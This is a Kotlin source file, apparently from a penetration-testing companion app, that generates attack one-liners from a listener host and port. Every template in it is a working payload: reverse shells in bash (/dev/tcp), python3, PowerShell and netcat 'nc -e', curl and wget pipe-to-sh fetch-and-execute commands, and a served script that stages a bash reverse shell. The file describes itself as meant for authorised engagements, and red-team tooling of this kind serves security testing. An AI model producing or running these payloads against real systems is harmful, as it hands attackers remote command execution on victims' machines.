package com.valkyrie.companion

/**
 * Payload generator — reverse-shell and fetch-exec one-liners for authorised engagements, built from
 * an LHOST/LPORT. Pure string templates (unit-tested); [PayloadServer] hosts the served path.
 */
enum class PayloadType(val label: String, val servePath: String? = null) {
    BASH_TCP("bash /dev/tcp"),
    PYTHON("python3"),
    POWERSHELL("powershell"),
    NC_E("nc -e"),
    CURL_EXEC("curl | sh (served)", "payload.sh"),
    WGET_EXEC("wget | sh (served)", "payload.sh"),
}

object PayloadGen {
    fun generate(type: PayloadType, lhost: String, lport: Int): String = when (type) {
        PayloadType.BASH_TCP ->
            "bash -i >& /dev/tcp/$lhost/$lport 0>&1"
        PayloadType.PYTHON ->
            "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$lhost\",$lport));" +
                "[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"
        PayloadType.POWERSHELL ->
            "powershell -nop -c \"\$c=New-Object System.Net.Sockets.TCPClient('$lhost',$lport);" +
                "\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$s.Read(\$b,0,\$b.Length)) -ne 0)" +
                "{;\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$r=(iex \$d 2>&1|Out-String);" +
                "\$r2=\$r+'PS '+(pwd).Path+'> ';\$sb=([text.encoding]::ASCII).GetBytes(\$r2);" +
                "\$s.Write(\$sb,0,\$sb.Length);\$s.Flush()};\$c.Close()\""
        PayloadType.NC_E ->
            "nc -e /bin/sh $lhost $lport"
        PayloadType.CURL_EXEC ->
            "curl -s http://$lhost:$lport/${type.servePath} | sh"
        PayloadType.WGET_EXEC ->
            "wget -qO- http://$lhost:$lport/${type.servePath} | sh"
    }

    /** The body a served fetch-exec payload should return (a staged reverse shell). */
    fun servedBody(lhost: String, lport: Int): String =
        "#!/bin/sh\n" + generate(PayloadType.BASH_TCP, lhost, lport) + "\n"
}
